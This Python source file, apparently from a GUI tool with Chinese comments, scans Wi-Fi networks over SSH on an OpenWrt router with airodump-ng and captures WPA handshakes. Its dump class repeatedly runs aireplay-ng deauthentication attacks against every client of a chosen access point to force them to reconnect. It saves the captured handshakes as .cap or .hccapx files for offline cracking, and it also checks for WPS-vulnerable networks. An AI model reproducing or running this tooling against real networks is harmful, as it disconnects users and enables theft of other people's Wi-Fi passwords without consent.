import copy
import getpass
import os
import threading
import time
import typing
import unittest
import struct

import paramiko
from PySide6.QtCore import QObject
from PySide6.QtCore import Signal

from mlib.file_tool import scan_directory
from mlib.shell_exec import ShellExec
from mlib.ssh_utils import SSHClientWarp
from modules.ui_manager.network_manager.packet_capture.joblib import PCMessageBase
from modules.ui_manager.network_manager.packet_capture.public.pcap_utils import (wifi_info_by_csv,
                                                                                 analysis_pcap_handshake,
                                                                                 wps_info_by_pcap,
                                                                                 analysis_hccapx_handshake)
from modules.ui_manager.network_manager.packet_capture.openwrt.public.context import OPCContext
from modules.ui_manager.network_manager.packet_capture.public.work_dir import AbstractWorkDir, WorkDirFactory


class AirodumpNgWrapper:
    def start(self):
        pass

    def stop(self):
        pass

    def poll(self) -> typing.Union[typing.NoReturn, int]:
        pass


class UbuntuAirodumpNg(AirodumpNgWrapper):
    def __init__(self, cmd, shell_exec):
        self._cmd = f'airodump-ng {cmd}'
        self._shell_exec = shell_exec
        self._proc = None

    def start(self):
        self._proc = self._shell_exec.sudo_popen(self._cmd)

    def stop(self):
        if self._proc and self._proc.poll() == None:
            self._proc.kill()
        self._proc = None


class OpenWrtAirodumpNg(AirodumpNgWrapper):
    def __init__(self, cmd, ssh_warp):
        self._cmd = f'airodump-ng {cmd} &'
        self._pid: int = 0
        self._channel: paramiko.Channel = None
        self._exec_result = None
        self._return_code = 0
        self._ssh_warp: SSHClientWarp = ssh_warp

    def start(self):
        if self._pid != 0:
            return
        self._pid = 0
        self._channel = None

        cmd = self._ssh_warp.build_cmd([
            self._cmd,
            'PID=$!',
            'echo $PID',
            "while [ ! -z $(ps | grep $PID | awk '{print $1}' | grep ^$PID$) ];do",
            "    sleep 1 &>/dev/null",
            "done",
        ])
        cmd_out = self._ssh_warp.exec(cmd, get_pty=True)
        stdout = cmd_out[1]
        channel = stdout.buffer.channel  # 通道
        channel: paramiko.Channel
        while not channel.recv_ready():
            time.sleep(0.05)
        data = channel.recv(1024).strip(b' \r\n').split(b'\r\n')
        if data and data[0].isdigit():
            self._pid = eval(data[0])
            self._channel = channel
            self._exec_result = cmd_out
        else:
            raise RuntimeError("airodump-ng启动失败")

    def stop(self):
        if isinstance(self._pid, int) and self._pid != 0:
            self._ssh_warp.exec_cmd(f"kill -9 {self._pid}")
        self._exec_result = None
        self._channel = None
        self._pid = 0

    def poll(self) -> typing.Union[typing.NoReturn, int]:
        if self._pid != 0 and self._channel:
            if self._channel.exit_status_ready():
                self._exec_result = None
                return self._channel.exit_status
            else:
                return None

        if self._exec_result != None:
            self._exec_result = None
        return 0


class AirodumpNgCommand(AirodumpNgWrapper, QObject):
    def __init__(self, parent=None):
        super(AirodumpNgCommand, self).__init__(parent)
        self._stop = threading.Event()
        self._stoped = threading.Event()
        self._stop.set()
        self._stoped.clear()
        self.temp_dir = None
        self._thread = threading.Thread(target=self.execute)    # 核心逻辑，调用线程的run执行execute

    def start(self):
        if self._thread.is_alive():
            return False
        self._stop.set()
        self._stoped.clear()
        self._thread.start()
        return True

    def stop(self):
        if not self.is_running():
            return
        self._stop.clear()
        self._stoped.wait()

    def poll(self) -> typing.Union[typing.NoReturn, int]:
        return None if self._thread.is_alive() else 0

    def is_running(self):
        return self._thread.is_alive()

    def execute(self):
        pass

    def result(self):
        pass


class OpenWrtAirodumpNgScan(AirodumpNgCommand):
    updated = Signal(dict)  # updated(wifi_table)

    def __init__(self, context: OPCContext, parent=None):
        super().__init__(parent)
        self.channel = context.channel
        self.interface = context.interface
        self.work_dir: AbstractWorkDir = context.work_dir
        self.ssh_warp = context.ssh_warp
        self.context = context

    def execute(self):
        try:
            self._stoped.clear()
            context: OPCContext = self.context
            ssh_warp: SSHClientWarp = self.ssh_warp
            channel = self.channel
            interface = self.interface
            # 启动 airodump-ng 扫描进程 开始扫描wifi信号
            context.success('工作目录创建完成')
            filename = self._mk_work_dir()
            if self.context.depends.reaver:
                args = ['-c', channel, interface, '-w', filename, '-o', 'csv', '-o', 'pcap', '--background', '1']
            else:
                args = ['-c', channel, interface, '-w', filename, '-o', 'csv', '--background', '1']
            airodump_ng = OpenWrtAirodumpNg(' '.join(args), ssh_warp)
            airodump_ng.start()

            # 扫描信号
            context.info('信号扫描开始')
            while airodump_ng.poll() is None:
                self.sync_wifi_table()
                if not self._stop.is_set():  # 停止事件
                    break
                time.sleep(1)
            # 结束 airodump-ng 扫描进程
            if airodump_ng.poll() is None:
                try:
                    airodump_ng.stop()
                except paramiko.ssh_exception.SSHException:
                    self.context.error("SSH已断开，请尝试在设置面板重连！")
                    return

            # 扫描检测到的信号信息储存文件
            wifi_table = self.sync_wifi_table()
            context.success('信号扫描完成')

            # 清理抓包緩存文件
            context.success('工作目录清理完成')
            self.work_dir.destroy()
            self.work_dir = None
        finally:
            self._stoped.set()

        return wifi_table

    def result(self):
        return copy.deepcopy(self.context.wifi_table)

    def sync_wifi_table(self):
        """
        扫描检测到的信号信息储存文件,检索wifi信息并刷新界面显示
        :return:
        """
        context = self.context
        # 同步本地文件
        self.work_dir: AbstractWorkDir
        self.work_dir.sync_dir()

        wifi_table = copy.deepcopy(context.wifi_table)

        # 检测扫描出的信号
        files = scan_directory(self.work_dir.local_dir, file_types=('.csv',))
        if files:
            filepath = files[0]
            wifi_table = wifi_info_by_csv(filepath, wifi_table)

        # 检测是否存在支持WPS的信号
        if context.depends.reaver and wifi_table:
            files = scan_directory(self.work_dir.local_dir, file_types=('.cap','.pcap'))
            if files:
                filepath = files[0]
                wifi_table = wps_info_by_pcap(filepath, wifi_table)
        # 检测是否已经抓到包了
        wifi_table = self.examine_dir_hccapx(wifi_table)

        wifi_table = self.examine_dir_txt(wifi_table)

        if context.wifi_table != wifi_table:
            context.wifi_table.clear()
            context.wifi_table.update(wifi_table)
            self.updated.emit(wifi_table)
        # 检测是否抓到包
        return wifi_table

    def get_hccapx_mac(self, hccapx_file_path):

        with open(hccapx_file_path, "rb") as f:
            while True:
                chunk = f.read(393)
                if len(chunk) < 393:
                    break
                (
                    signature, version, msg_pair, essid_len,
                    essid, keyver, keymic, mac_ap, nonce_ap,
                    mac_sta, nonce_sta, eapol_len, eapol
                ) = struct.unpack("<IIBB32sB16s6s32s6s32sH256s", chunk)
        return ":".join(f"{b:02x}" for b in mac_ap)

                # print("ESSID:", essid[:essid_len].decode(errors='ignore'))
                # print("AP MAC:", ":".join(f"{b:02x}" for b in mac_ap))
                # print("STA MAC:", ":".join(f"{b:02x}" for b in mac_sta))
                # print("Nonce AP:", nonce_ap.hex())
                # print("Nonce STA:", nonce_sta.hex())
                # print("EAPOL ({} bytes):".format(eapol_len), eapol[:eapol_len].hex())
                # print("MIC:", keymic.hex())
                # print("-" * 60)

    def get_txt_mac(self, path):
        with open(path, "r") as rf:
            info = rf.read().split("\t")
            password = info[2]
            name = info[0]
            mac = info[1]
            if password:
                return mac

    def examine_dir_txt(self, wifi_table):
        for file_txt in os.listdir(self.context.save_dir):
            if not file_txt.endswith("txt"):
                continue
            try:
                mac = self.get_txt_mac(f"{self.context.save_dir}{os.sep}{file_txt}")
            except Exception:
                mac = ''

            if wifi_table.get(mac):
                wifi_table[mac]["captured"] = True

        return wifi_table

    def examine_dir_hccapx(self, wifi_table: dict):
        for file_hccapx in os.listdir(self.context.save_dir):
            if not file_hccapx.endswith(".hccapx"):
                continue
            mac = self.get_hccapx_mac(self.context.save_dir + os.sep + file_hccapx).upper()

            if wifi_table.get(mac):
                if wifi_table[mac]["essid"] == file_hccapx[:-7]:
                    wifi_table[mac]["captured"] = True
        return wifi_table

    def _mk_work_dir(self):
        """
        创建抓包临时工作目录
        :param work_dir:
        :return:
        """
        # 创建抓包临时工作目录
        context = self.context
        factory = WorkDirFactory()
        self.work_dir = factory.create(self.context.local_work_dir,
                                       self.context.remote_work_dir,
                                       self.context.ssh_warp,
                                       context.fs_type,
                                       use_subdir=True)

        return f'{self.work_dir.remote_dir}/scan'


class OpenWrtAirodumpNgDump(AirodumpNgCommand):
    captured = Signal(str, str)  # bssid, output

    def __init__(self, bssid, context, parent=None):
        """
        主要的抓包实现
        :param bssid: AP Mac '00:11:22:33:44:55'
        :param context: OPCContext
        :param parent:
        """
        super(OpenWrtAirodumpNgDump, self).__init__(parent)
        wifi_info = context.wifi_table.get(bssid)
        self.bssid = bssid  # AP Mac
        self.power = wifi_info['power']
        self.name = wifi_info['essid']
        self.channel = wifi_info['channel']  # AP信道
        self.interface = context.interface  # 网络接口
        self.work_dir = context.work_dir  # 工作目录
        self.save_dir = context.save_dir.rstrip('/')  # 握手包储存目录
        self.ssh_warp: SSHClientWarp = context.ssh_warp  # SSH客户端
        self.context = context
        self.work_dir: AbstractWorkDir = None
        self.output = None

    def start(self):
        return super(OpenWrtAirodumpNgDump, self).start()   # python2遗留的旧的语法，不知道为什么这样作

    def execute(self):
        # 最终执行的函数
        try:
            self._stoped.clear()
            self.output = None
            context: OPCContext = self.context
            ssh_warp = self.ssh_warp
            wifi_table = {}

            # 创建抓包临时工作目录
            context.success('工作目录创建完成')
            filename = self._mk_work_dir()

            # 启动抓包程序
            context.info(f'开始抓取：{self.name} 的握手包')
            channel = self.channel
            interface = self.interface
            bssid = self.bssid
            args = ['-c', channel, interface, '-w', filename, '-o', 'csv', '-o', 'pcap', '--bssid', bssid, '--background',
                    '1']
            airodump_ng = OpenWrtAirodumpNg(' '.join(args), ssh_warp)
            airodump_ng.start()

            wait_time = 10
            pcap_file = None
            # 开始抓包
            while airodump_ng.poll() is None:

                # 如果用户点击停止或者抓到包就停止抓包
                if not self._stop.is_set() or pcap_file is not None:  # stop
                    break

                # 每隔20秒攻击连接到bssid路由器的客户端使其下线
                if wait_time >= 20:
                    clients = self._get_clients()
                    attack_count = max(5, len(clients))
                    if len(clients):
                        context.text(f'攻击客户端 * {len(clients)}')
                    else:
                        context.text(f'没有客户端，正在等待客户端')
                    for client in clients:
                        ssh_warp.exec_cmd(
                            f'aireplay-ng -0 {attack_count} -a {bssid} -c {client} {interface} --ignore-negative-one')
                        time.sleep(1)
                        pcap_file = self._get_valid_pcap(wifi_table)
                        if pcap_file:
                            break
                    wait_time = 0
                    context.info('等待20秒后再次攻击')

                # 等待5秒钟检查抓包结果
                if wait_time % 5 == 0 and pcap_file is None:
                    pcap_file = self._get_valid_pcap(wifi_table)
                    if pcap_file:
                        break
                time.sleep(1)
                wait_time += 1

            # 最后检测一遍握手包
            cap_file, ext = self._get_valid_cap(wifi_table)

            if cap_file is not None:
                context.text(f'已抓到 {self.name} 的握手包', PCMessageBase.TextColor.brightGreen)
                # wifi_info = analysis_pcap_handshake(wifi_table, cap_file)
                # print(wifi_info)
                self.save_dir: str
                # 修改
                # self.output = f'{self.save_dir}/{self.bssid.replace(":", "-")}.{ext}'
                self.output = f'{self.save_dir}/{self.name}.{ext}'
                # 建立一个文档，保存wifi部分信息
                with open(self.save_dir + "/包信息.txt", "a+") as fw:
                    fw.write(f"{self.name}\t\t{self.power}\n")
                ShellExec.cp(cap_file, self.output)
                ShellExec.chown(getpass.getuser(), self.output)
                self.captured.emit(self.bssid, self.output)
            else:
                context.text(f'未抓到 {self.name} 的握手包', PCMessageBase.TextColor.brightRed)

            # 清理抓包緩存文件
            context.text('清理工作目录', '#B5E742')
            self.work_dir.destroy()
            self.work_dir = None
        finally:
            self._stoped.set()

    def result(self):
        if self.output:
            return self.output
        return None

    def _mk_work_dir(self):
        """
        创建抓包临时工作目录
        :param work_dir:
        :return:
        """
        # 创建抓包临时工作目录
        context = self.context
        factory = WorkDirFactory()
        self.work_dir = factory.create(self.context.local_work_dir,
                                       self.context.remote_work_dir,
                                       self.context.ssh_warp,
                                       context.fs_type,
                                       use_subdir=True)

        return f'{self.work_dir.remote_dir}/cap'

    def _get_valid_pcap(self, wifi_table):
        self.work_dir.sync_dir()
        pcap_files = scan_directory(self.work_dir.local_dir, file_types=('.cap',))
        if pcap_files:
            analysis_pcap_handshake(wifi_table, pcap_files[0])
            if self.bssid in wifi_table:
                return pcap_files[0]
        return None

    def _get_valid_cap(self, wifi_table):
        pcap_file = self._get_valid_pcap(wifi_table)
        if pcap_file:
            hccapx_files = scan_directory(self.work_dir.local_dir, file_types=('.hccapx',))
            if hccapx_files:
                return hccapx_files[0], 'hccapx'
        return pcap_file, 'cap'

    def _get_clients(self):
        clients = []
        self.work_dir.sync_dir()

        csv_files = scan_directory(self.work_dir.local_dir, file_types=('.csv',))
        if not csv_files:
            return clients
        csv_file = csv_files[0]
        wifi_info = wifi_info_by_csv(csv_file)
        if self.bssid in wifi_info and wifi_info[self.bssid]['client']:
            client = wifi_info[self.bssid]['client']
            for bssid, info in client.items():
                clients.append((bssid, info['power']))
        clients.sort(key=lambda info: abs(int(info[1])) if info[1].isdigit() else 0, reverse=True)
        return list(set([client[0] for client in clients]))


class AirodumpNgTestCase(unittest.TestCase):
    def test_handshake(self):
        pcap_file = "../test/test1.cap"
        pcap_file = os.path.abspath(pcap_file)
        wifi_table = {}
        analysis_pcap_handshake(wifi_table, pcap_file)
        self.assertIsNotNone(wifi_table.get('28:10:7B:94:BB:29'))
        self.assertIsNotNone(wifi_table.get('F8:1A:67:E5:05:62'))